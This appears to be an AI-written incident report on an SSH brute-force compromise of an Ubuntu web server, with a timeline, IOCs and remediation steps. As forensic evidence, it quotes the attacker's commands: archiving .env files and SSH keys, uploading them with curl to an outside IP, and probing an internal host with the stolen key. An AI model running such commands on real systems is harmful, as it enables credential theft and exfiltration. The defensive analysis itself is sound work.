All claims accepted. Here is the full incident report.

---

# Incident Report — web01 (Ubuntu 22.04 LTS)

## Executive Summary

The `deploy` service account on web01 was compromised via SSH password brute-force on **April 13 at 02:13 UTC**. The attacker exfiltrated application secrets, configuration files, and SSH keys, then attempted lateral movement to an internal host. No persistent backdoors were installed.

---

## Timeline of Events

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Brute-force begins — 46 password attempts against `deploy` from `198.51.100.147` at 3-second intervals |
| 02:13:22 | Password guessed — attacker logs in as `deploy` via SSH password auth |
| 02:13–02:37 | Post-compromise activity (see below) |
| 02:37:42 | Attacker session ends |

## Findings

### 1. Initial Access: SSH Brute-Force (CONFIRMED)
**Confidence: High** — directly observed in `auth.log` lines 225–271.

IP `198.51.100.147` launched 46 failed password attempts against user `deploy` over ~2 minutes with exact 3-second intervals, then succeeded on attempt 47. The mechanical timing is consistent with automated tooling (Hydra, Medusa, etc.). The attack occurred at 02:11 — an off-hours window likely chosen to avoid detection.

### 2. Data Exfiltration (CONFIRMED)
**Confidence: High** — directly recorded in `deploy`'s bash history (lines 19–21).

The attacker:
1. Archived sensitive files into a hidden tar file: `tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh`
2. Uploaded the archive to their own server: `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u`
3. Deleted the local copy: `rm -f /tmp/.c.tgz`

**What was stolen:**
- **`/var/www/shop/.env`** — Laravel environment file, typically containing database credentials, the APP_KEY encryption secret, mail/SMTP credentials, and third-party API keys
- **`/var/www/shop/config/`** — application configuration directory
- **`/home/deploy/.ssh/`** — SSH private keys (id_ed25519), known_hosts, and potentially authorized_keys

### 3. Lateral Movement Attempt (INFERENCE)
**Confidence: Medium** — recorded in bash history (line 23), but outcome unknown.

The attacker ran: `ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'`

This used the deploy account's stolen SSH key to probe internal host `10.20.0.31`. The `-o StrictHostKeyChecking=no` flag bypasses host key verification — a hallmark of an attacker exploring unfamiliar infrastructure. Whether the connection succeeded cannot be confirmed from web01's logs alone.

### 4. No Persistence Installed (CONFIRMED)
**Confidence: High** — full persistence scan of the filesystem returned clean.

No cron jobs, systemd units, SSH authorized_keys modifications, backdoor accounts, shell init changes, ld.so.preload, or rc.local entries were found. The attacker focused on smash-and-grab data theft rather than maintaining long-term access.

### 5. Background SSH Scanning (CONFIRMED)
**Confidence: High** — 15 single-attempt probes from distinct IPs against generic usernames (oracle, admin, test, user, ubuntu). This is normal internet noise and unrelated to the targeted attack.

---

## Indicators of Compromise

| IOC | Type | Context |
|---|---|---|
| `198.51.100.147` | IPv4 | Attacker IP — brute-force source, exfil destination |
| `http://198.51.100.147:8000/u` | URL | Exfiltration endpoint |
| `10.20.0.31` | IPv4 (internal) | Lateral movement target |
| `/tmp/.c.tgz` | File path | Exfil staging archive (deleted) |

---

## Recommended Immediate Actions

1. **Rotate all credentials** in `/var/www/shop/.env` — database passwords, APP_KEY, API keys, SMTP credentials
2. **Revoke and regenerate** deploy's SSH keys on all hosts that trust them
3. **Investigate `10.20.0.31`** for signs of compromise via the stolen key
4. **Disable password authentication** in sshd_config — all legitimate users already use publickey
5. **Implement fail2ban** or equivalent rate-limiting on SSH
6. **Audit the `deploy` account** — a service account should not have password auth enabled